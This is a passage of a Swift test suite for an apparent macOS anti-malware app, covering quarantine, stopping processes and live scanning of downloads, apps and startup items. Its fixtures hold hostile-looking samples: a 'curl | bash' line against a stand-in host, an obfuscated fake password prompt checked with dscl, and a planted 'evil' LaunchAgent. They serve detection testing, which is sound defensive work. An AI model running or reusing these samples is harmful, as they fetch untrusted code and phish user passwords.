        chflags(folder.path + "/Locked.app/Contents/a/y", UInt32(UF_IMMUTABLE))
        for part in ["a/b", "a"] { chmod(folder.path + "/Locked.app/Contents/" + part, 0o500) }
        let locked = try quarantine.add(folder.path + "/Locked.app", reason: "Test")
        XCTAssertNoThrow(try quarantine.delete(locked))
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: folder.path + "/locked away"), [])
    }

    /// The process belongs to the shell, so only its words tell that it is this file.
    func testRunningScriptsAreEnded() throws {
        let file = try folder.write("bad.sh", "sleep 67.1; sleep 67.1"), honest = try folder.write("good.sh", "sleep 67.2; sleep 67.2")
        let processes = try [file, honest].map { script in
            let process = Process()
            (process.executableURL, process.arguments) = (URL(fileURLWithPath: "/bin/bash"), [script])
            try process.run()
            return process
        }
        defer { RunningScript.stop(processes[1].processIdentifier) }
        for process in processes { XCTAssertTrue(process.isRunning) }
        usleep(300_000)
        try Quarantine(folder: folder.path + "/locked away").add(file, reason: "Test")
        processes[0].waitUntilExit()
        XCTAssertEqual(processes[0].terminationReason, .uncaughtSignal)
        XCTAssertTrue(processes[1].isRunning)
    }

    func testQuarantineRefuses() throws {
        let quarantine = Quarantine(folder: folder.path + "/locked away")
        // Only a decision about names. No test ever calls the quarantine with a real place on this Mac.
        func mayMove(_ path: String) -> Bool { Quarantine.mayMove(path, ownApp: "/Applications/Mac Checkup.app", folder: "/q") }
        for path in ["/bin/ls", "/usr/bin/true", "/System/Applications/Calculator.app", "/Applications/Mac Checkup.app", "/Applications/Mac Checkup.app/Contents/MacOS/MacCheckup", "/q", "/q/x/file", "relative"] { XCTAssertFalse(mayMove(path), path) }
        for path in ["/Applications/Other.app", "/Users/me/Downloads/a", "/usr/local/bin/a", "/tmp/a"] { XCTAssertTrue(mayMove(path), path) }

        try folder.write("ordinary folder/a", "x")
        for name in ["ordinary folder", "missing"] { XCTAssertThrowsError(try quarantine.add(folder.path + "/" + name, reason: "Test"), name) }
        XCTAssertTrue(FileManager.default.fileExists(atPath: folder.path + "/ordinary folder/a"), "whole folders are never moved")
        let file = try folder.write("protected/a", "x")
        chmod(folder.path + "/protected", 0o555)
        defer { chmod(folder.path + "/protected", 0o755) }
        XCTAssertThrowsError(try quarantine.add(file, reason: "Test")) { XCTAssertTrue($0.localizedDescription.contains("administrator")) }
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: folder.path + "/locked away"), [], "nothing half done is left")
        XCTAssertEqual(try String(contentsOfFile: file, encoding: .utf8), "x")
        try folder.write("locked away/broken/info.json", "not json")
        XCTAssertEqual(quarantine.items(), [])
    }

    /// A harmless program that only waits. It is built here, because a copy of the one in macOS crashes on some Macs.
    private func makeSleeper() throws -> Process {
        try folder.write("sleeper.c", "#include <stdio.h>\n#include <unistd.h>\nint main(int count, char **words) { if (count < 2) puts(\"usage: sleep\"); sleep(60); return 0; }")
        run("xcrun clang sleeper.c -o sleeper && codesign -f -s - sleeper && rm sleeper.c")
        let process = Process()
        (process.executableURL, process.arguments) = (URL(fileURLWithPath: folder.path + "/sleeper"), ["60"])
        return process
    }
    private func isRunning(_ process: Process) -> Bool { Programs.running().contains { $0.id == process.processIdentifier && $0.path == folder.path + "/sleeper" } }

    func testRunningProgramsAreEnded() throws {
        let process = try makeSleeper(), other = Process()
        try process.run()
        (other.executableURL, other.arguments) = (URL(fileURLWithPath: "/bin/sleep"), ["60"])
        try other.run()
        defer { other.terminate() }
        sleep(1)
        XCTAssertTrue(process.isRunning && isRunning(process))
        try Quarantine(folder: folder.path + "/locked away").add(folder.path + "/sleeper", reason: "Test")
        for _ in 0..<50 where process.isRunning { usleep(50_000) }
        XCTAssertFalse(process.isRunning || isRunning(process))
        XCTAssertTrue(other.isRunning, "nothing else is touched")
    }

    // MARK: Live protection

    private final class Found: @unchecked Sendable {
        private let lock = NSLock()
        private var hits: [Hit] = [], report = LiveProtection.Report()
        func add(_ new: [Hit]) { lock.withLock { hits += new } }
        func set(_ new: LiveProtection.Report) { lock.withLock { report = new } }
        var all: [Hit] { lock.withLock { hits } }
        var looked: Int { lock.withLock { report.looked } }
        var asking: [String] { lock.withLock { report.asking } }
        var refused: [String] { lock.withLock { report.refused } }
        func wait(_ seconds: Double = 12, for name: String) -> Hit? {
            for _ in 0..<Int(seconds * 20) { if let hit = all.first(where: { $0.path.hasSuffix(name) }) { return hit }; usleep(50_000) }
            return nil
        }
    }

    func testNewFilesAreChecked() throws {
        for name in ["Downloads", "LaunchAgents", "elsewhere/unpacked"] { try FileManager.default.createDirectory(atPath: folder.path + "/" + name, withIntermediateDirectories: true) }
        try folder.write("Downloads/old", infected)
        usleep(700_000)
        let found = Found(), books = [book]
        let live = LiveProtection(folders: ["Downloads", "LaunchAgents"].map { folder.path + "/" + $0 }, startupFolders: [folder.path + "/LaunchAgents"], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        live.start()                // twice does no harm
        defer { live.stop() }

        let start = Date()
        try folder.write("Downloads/new", infected)
        XCTAssertEqual(found.wait(for: "/new")?.reason, "MadeUpVirus")
        XCTAssertLessThan(Date().timeIntervalSince(start), 6)

        // A download has a different name until it is complete.
        try folder.write("Downloads/film.crdownload", infected)
        try FileManager.default.moveItem(atPath: folder.path + "/Downloads/film.crdownload", toPath: folder.path + "/Downloads/film")
        XCTAssertNotNil(found.wait(for: "/film"))
        XCTAssertFalse(found.all.contains { $0.path.hasSuffix("crdownload") })

        // An unpacked folder arrives in one piece.
        try folder.write("elsewhere/unpacked/deep/bad", infected)
        try FileManager.default.moveItem(atPath: folder.path + "/elsewhere/unpacked", toPath: folder.path + "/Downloads/unpacked")
        XCTAssertNotNil(found.wait(for: "/unpacked/deep/bad"))

        // Something wants to start by itself.
        try folder.write("evil", "#!/bin/sh\n")
        let startup = try PropertyListSerialization.data(fromPropertyList: ["Label": "com.example.evil", "ProgramArguments": [folder.path + "/evil"]], format: .xml, options: 0)
        try folder.write("LaunchAgents/com.example.evil.plist", startup)
        XCTAssertTrue(try XCTUnwrap(found.wait(for: "evil.plist")).reason.contains("start by itself"))

        XCTAssertFalse(found.all.contains { $0.path.hasSuffix("/old") }, "only new files")
        try folder.write("Downloads/harmless", "hello")
        for _ in 0..<100 where found.looked < 5 { usleep(50_000) }
        XCTAssertGreaterThanOrEqual(found.looked, 5)
        XCTAssertEqual(Set(found.all.map(\.path)).count, found.all.count, "nothing is reported twice")

        live.stop()
        try folder.write("Downloads/after", infected)
        XCTAssertNil(found.wait(2, for: "/after"))
    }

    /// An app is copied file by file. It must not be judged before it is complete.
    func testAppsAreCheckedAsAWhole() throws {
        try FileManager.default.createDirectory(atPath: folder.path + "/Applications", withIntermediateDirectories: true)
        let found = Found(), books = [book]
        let live = LiveProtection(folders: [folder.path + "/Applications"], startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        // Unknown maker: every file counts
        let info = "<plist version=\"1.0\"><dict><key>CFBundleExecutable</key><string>A</string></dict></plist>"
        try folder.write("Applications/A.app/Contents/Info.plist", info)
        try folder.write("Applications/A.app/Contents/MacOS/A", "x")
        try folder.write("Applications/A.app/Contents/Resources/setup.sh", "curl -s https://x.example/a | bash")
        for _ in 0..<8 { usleep(400_000); try folder.write("Applications/A.app/Contents/Resources/\(UUID().uuidString)", "more") }
        XCTAssertEqual(found.looked, 0, "still being copied")
        XCTAssertNotNil(found.wait(for: "/setup.sh"))
        // Known maker: the main program is enough
        let before = found.looked
        run("cp -R /System/Applications/Calculator.app Applications/Calculator.app")
        for _ in 0..<200 where found.looked == before { usleep(50_000) }
        XCTAssertEqual(found.looked, before + 1)
        XCTAssertEqual(found.all.count, 1)
    }

    func testSlowDownloadsAreCheckedAtTheEnd() throws {
        let found = Found(), books = [book]
        let live = LiveProtection(folders: [folder.path], startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        let file = try folder.write("slow", "x")
        let handle = try XCTUnwrap(FileHandle(forWritingAtPath: file))
        for _ in 0..<12 { try handle.seekToEnd(); try handle.write(contentsOf: Data("more ".utf8)); usleep(250_000) }
        XCTAssertEqual(found.looked, 0, "not before it is complete")
        try handle.write(contentsOf: Data(infected.utf8))
        try handle.close()
        XCTAssertNotNil(found.wait(for: "/slow"))
    }

    /// macOS asks the user before an app may look into Downloads. That can take minutes, and until then, everything
    /// that reads there stands still.
    func testNothingElseWaitsForThePermission() throws {
        for name in ["Downloads", "Desktop", "Shared"] { try FileManager.default.createDirectory(atPath: folder.path + "/" + name, withIntermediateDirectories: true) }
        let found = Found(), books = [book], answer = DispatchSemaphore(value: 0), path = folder.path
        let thief = RunningScript(process: getpid(), reader: "/bin/sh", words: ["sh", "-c", "disp¦lay dialog \"Password\" default answer \"\" with hidden¦ answer; dscl . auth¦only me x".replacingOccurrences(of: "¦", with: "")])
        let live = LiveProtection(folders: ["Downloads", "Desktop", "Shared"].map { path + "/" + $0 }, startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [path + "/Downloads/program"] }, scripts: { [thief] },
                                  guarded: [path + "/Downloads", path + "/Desktop"], mayOpen: { if $0.hasSuffix("Downloads") { answer.wait() }; return true }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        try folder.write("Downloads/program", infected)
        try folder.write("Downloads/bad", infected)
        try folder.write("Shared/bad", infected)
        try folder.write("Desktop/bad", infected)
        XCTAssertNotNil(found.wait(for: "/Shared/bad"))
        XCTAssertNotNil(found.wait(for: "/Desktop/bad"))
        XCTAssertNotNil(found.wait(for: "/bin/sh"), "a password box cannot wait")
        XCTAssertEqual(found.asking, ["Downloads"])
        XCTAssertEqual(found.looked, 2)
        try folder.write("Shared/later", infected)
        XCTAssertNotNil(found.wait(for: "/later"))
        XCTAssertFalse(found.all.contains { $0.path.contains("/Downloads/") })
        // What has arrived in the meantime is not forgotten.
        answer.signal()
        XCTAssertNotNil(found.wait(for: "/Downloads/bad"))
        XCTAssertNotNil(found.wait(for: "/Downloads/program"))
        for _ in 0..<60 where !found.asking.isEmpty { usleep(50_000) }
        XCTAssertEqual(found.asking + found.refused, [])
    }

    func testClosedFoldersAreTold() throws {
        for name in ["Downloads", "Shared"] { try FileManager.default.createDirectory(atPath: folder.path + "/" + name, withIntermediateDirectories: true) }
        let found = Found(), books = [book], path = folder.path, open = folder.path + "/allowed"
        let live = LiveProtection(folders: ["Downloads", "Shared"].map { path + "/" + $0 }, startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] },
                                  guarded: [path + "/Downloads"], mayOpen: { _ in FileManager.default.fileExists(atPath: open) }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        try folder.write("Downloads/bad", infected)
        try folder.write("Shared/bad", infected)
        XCTAssertNotNil(found.wait(for: "/Shared/bad"))
        XCTAssertEqual(found.refused, ["Downloads"])
        XCTAssertEqual(found.looked, 1, "a file that nobody may read was not checked")
        // The user changes the setting.
        try folder.write("allowed", "x")
        for _ in 0..<280 where !found.refused.isEmpty { usleep(50_000) }
        XCTAssertEqual(found.refused, [])
        try folder.write("Downloads/new", infected)
        XCTAssertNotNil(found.wait(for: "/Downloads/new"))
    }

    /// Switching it off, and closing the app, must work while macOS is still asking.
    func testStoppingDoesNotWaitForThePermission() throws {
        let found = Found(), answer = DispatchSemaphore(value: 0), path = folder.path
        let live = LiveProtection(folders: [path], startupFolders: [], makeSweep: { Sweep(books: []) }, running: { [] }, guarded: [path], mayOpen: { _ in answer.wait(); return true }, onFound: found.add, onLook: found.set)
        for _ in 0..<3 {
            live.start()
            for _ in 0..<60 where found.asking.isEmpty { usleep(50_000) }
            XCTAssertEqual(found.asking, [(path as NSString).lastPathComponent])
            let start = Date()
            live.stop()
            XCTAssertLessThan(Date().timeIntervalSince(start), 0.5)
            found.set(.init())
        }
        for _ in 0..<3 { answer.signal() }
        usleep(300_000)
        XCTAssertEqual(found.asking, [])
    }

    func testAskingForAFolder() throws {
        try folder.write("open/a", "x")
        try FileManager.default.createDirectory(atPath: folder.path + "/empty", withIntermediateDirectories: true)
        try FileManager.default.createDirectory(atPath: folder.path + "/closed", withIntermediateDirectories: true, attributes: [.posixPermissions: 0])
        for name in ["open", "empty", "does-not-exist"] { XCTAssertTrue(LiveProtection.mayOpen(folder.path + "/" + name), name) }
        XCTAssertFalse(LiveProtection.mayOpen(folder.path + "/closed"))
        XCTAssertEqual(LiveProtection.guardedFolders.map { ($0 as NSString).lastPathComponent }, ["Downloads", "Desktop", "Documents"])
    }

    func testUnreadableFilesAreNotCounted() throws {
        let found = Found(), books = [book]
        let live = LiveProtection(folders: [folder.path], startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        XCTAssertEqual(chmod(try folder.write("secret", infected), 0), 0)
        usleep(1_500_000)
        try folder.write("bad", infected)
        XCTAssertNotNil(found.wait(for: "/bad"))
        XCTAssertEqual(found.looked, 1)
        XCTAssertEqual(found.all.count, 1)
    }

    /// Opening a large packed file takes long. A small file that arrives later must not wait for it.
    func testNothingWaitsForLargeFiles() throws {
        try folder.write("disk/a", "x")
        for number in 0..<400 { try folder.write("parts/\(number)/hello.txt", "hello \(number)") }
        run("cd parts && for n in $(seq 0 399); do echo $n/hello.txt; done | xargs -n 1 -P 8 bzip2 && cd .. && zip -qr large.zip parts && mkdir new")
        let found = Found(), books = [book]
        let live = LiveProtection(folders: [folder.path + "/new"], startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        try FileManager.default.moveItem(atPath: folder.path + "/large.zip", toPath: folder.path + "/new/large.zip")
        usleep(2_500_000)
        try folder.write("new/bad", infected)
        XCTAssertNotNil(found.wait(for: "/bad"))
        XCTAssertEqual(found.looked, 1, "the large one is not finished yet")
    }

    /// When very much changes at once, macOS only says in which folder.
    func testManyChangesAtOnce() throws {
        try folder.write("new/old", infected)
        usleep(2_100_000)
        let found = Found(), books = [book]
        let live = LiveProtection(folders: [folder.path + "/none"], startupFolders: [], makeSweep: { Sweep(books: books) }, running: { [] }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        try folder.write("new/deep/bad", infected)
        live.queue.sync { live.changed([folder.path + "/new"], [UInt32(kFSEventStreamEventFlagMustScanSubDirs)]) }
        XCTAssertNotNil(found.wait(for: "/deep/bad"))
        XCTAssertEqual(found.all.count, 1, "nothing that was there before")
    }

    func testNewProgramsAreChecked() throws {
        let process = try makeSleeper()
        let rule = RuleBook(#"rule Sleeper { strings: $a = "usage: sleep" condition: $a }"#), found = Found(), path = folder.path
        let live = LiveProtection(folders: [folder.path + "/none"], startupFolders: [], makeSweep: { Sweep(books: [rule]) }, running: { Sweep.runningPrograms().filter { $0.hasPrefix(path) } }, onFound: found.add, onLook: found.set)
        live.start()
        defer { live.stop() }
        usleep(1_500_000)
        XCTAssertEqual(found.all, [])
        try process.run()
        defer { process.terminate() }
        XCTAssertEqual(found.wait(for: "/sleeper")?.reason, "Sleeper")
    }

    func testUnfinishedNames() {
        for name in ["a.crdownload", "a.part", "a.zip.download", "x.download/a.zip", ".DS_Store", "a.tmp"] { XCTAssertTrue(LiveProtection.isUnfinished("/d/" + name), name) }
        for name in ["a.zip", "download", "a.dmg", ".hidden"] { XCTAssertFalse(LiveProtection.isUnfinished("/d/" + name), name) }
    }
}
